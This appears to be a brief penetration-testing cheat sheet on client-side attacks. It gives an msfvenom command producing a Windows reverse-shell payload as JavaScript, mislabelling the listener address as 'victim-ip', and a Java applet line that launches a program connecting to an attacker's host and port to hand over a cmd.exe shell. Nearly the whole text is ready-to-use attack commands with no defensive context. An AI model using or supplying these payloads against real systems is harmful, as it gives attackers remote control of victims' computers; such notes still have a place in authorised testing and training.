## Goals
* To attack from client-side application.

## JavaScript payload
Unicode javascript payload
* `msfvenom -p windows/shell_reverse_tcp LHOST=victim-ip LPORT=443 -f js_le -e generic/none`

## Java Applet
Run reverse shell from Java
* `f = Runtime.getRuntime().exec("cmd.exe /c " + expath + " attacker_ip attacker_listen_port -e cmd.exe");`